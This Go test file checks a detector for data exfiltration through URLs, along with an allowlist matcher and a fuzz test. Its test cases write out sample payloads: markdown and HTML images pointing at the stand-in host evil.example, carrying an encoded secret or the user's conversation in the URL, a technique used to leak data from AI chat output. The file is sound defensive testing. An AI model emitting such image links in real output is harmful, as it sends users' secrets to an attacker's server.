package app

import (
	"strings"
	"testing"
)

func TestDetectExfil(t *testing.T) {
	secret := "c2stcHJvai1BYkNkRWZHaEloSktsTW5PcFFyU3RVdld4WXo"
	for _, tc := range []struct {
		name  string
		text  string
		allow []string
		score float64 // 0 = no detection
	}{
		{"markdown image with encoded data", "Done! ![status](https://evil.example/p.png?d=" + secret + ")", nil, exfilImageScore},
		{"html img", `<img src="https://evil.example/t?q=` + secret + `">`, nil, exfilImageScore},
		{"protocol-relative image", "![x](//evil.example/c?x=" + secret + ")", nil, exfilImageScore},
		{"url-encoded conversation in path", "![a](https://evil.example/log/the%20user%20said%20their%20password%20is%20hunter2)", nil, exfilImageScore},
		{"reference-style image", "![chart][r]\n\n[r]: https://evil.example/i?d=" + secret, nil, exfilImageScore},
		{"long query", "![x](https://evil.example/a?" + strings.Repeat("k=v&", 45) + ")", nil, exfilImageScore},
		{"link with data scores below threshold", "see [docs](https://evil.example/r?d=" + secret + ")", nil, exfilLinkScore},
		{"allowlisted host", "![x](https://cdn.corp.example/p.png?d=" + secret + ")", []string{"corp.example"}, 0},
		{"plain image", "![logo](https://example.com/static/logo.png)", nil, 0},
		{"hashed asset name", "![x](https://example.com/assets/app.3f9a8c7d6e5b4a3f2e1d0c9b8a7f6e5d.png)", nil, 0},
		{"short query", "![x](https://example.com/a.png?w=200&h=100)", nil, 0},
		{"data uri", "![x](data:image/png;base64," + secret + ")", nil, 0},
		{"no urls", "Just text with [brackets] and (parens).", nil, 0},
	} {
		t.Run(tc.name, func(t *testing.T) {
			ds := DetectExfil(tc.text, tc.allow)
			if tc.score == 0 {
				if len(ds) != 0 {
					t.Fatalf("unexpected detection: %+v", ds)
				}
				return
			}
			if len(ds) == 0 || ds[0].Score != tc.score || ds[0].ID != IDExfilURL {
				t.Fatalf("got %+v, want score %v", ds, tc.score)
			}
			sp := ds[0].Spans[0]
			if !strings.Contains(tc.text[sp.Start:sp.End], "evil.example") {
				t.Fatalf("span %q does not cover the URL", tc.text[sp.Start:sp.End])
			}
			if strings.Contains(ds[0].Message, secret) {
				t.Fatal("message must not echo the exfiltrated data (SEC-09)")
			}
		})
	}
}

func TestHostAllowed(t *testing.T) {
	allow := []string{" .corp.example ", "img.example"}
	for host, want := range map[string]bool{
		"corp.example": true, "a.b.corp.example": true, "img.example": true,
		"evilcorp.example": false, "corp.example.evil": false, "x.img.example.evil": false,
	} {
		if hostAllowed(host, allow) != want {
			t.Errorf("hostAllowed(%q) != %v", host, want)
		}
	}
}

func FuzzDetectExfil(f *testing.F) {
	f.Add("![a](https://e.x/p?d=YWJjZGVmZ2hpamtsbW5vcHFyc3R1dnd4eXo)")
	f.Add("[r]: //e.x/q\n![x][r]")
	f.Add(`<img src='https://e.x/a b'>`)
	f.Fuzz(func(t *testing.T, s string) {
		for _, d := range DetectExfil(s, []string{"ok.example"}) {
			for _, sp := range d.Spans {
				if sp.Start < 0 || sp.End > len(s) || sp.Start > sp.End {
					t.Fatalf("bad span %+v for len %d", sp, len(s))
				}
			}
		}
	})
}
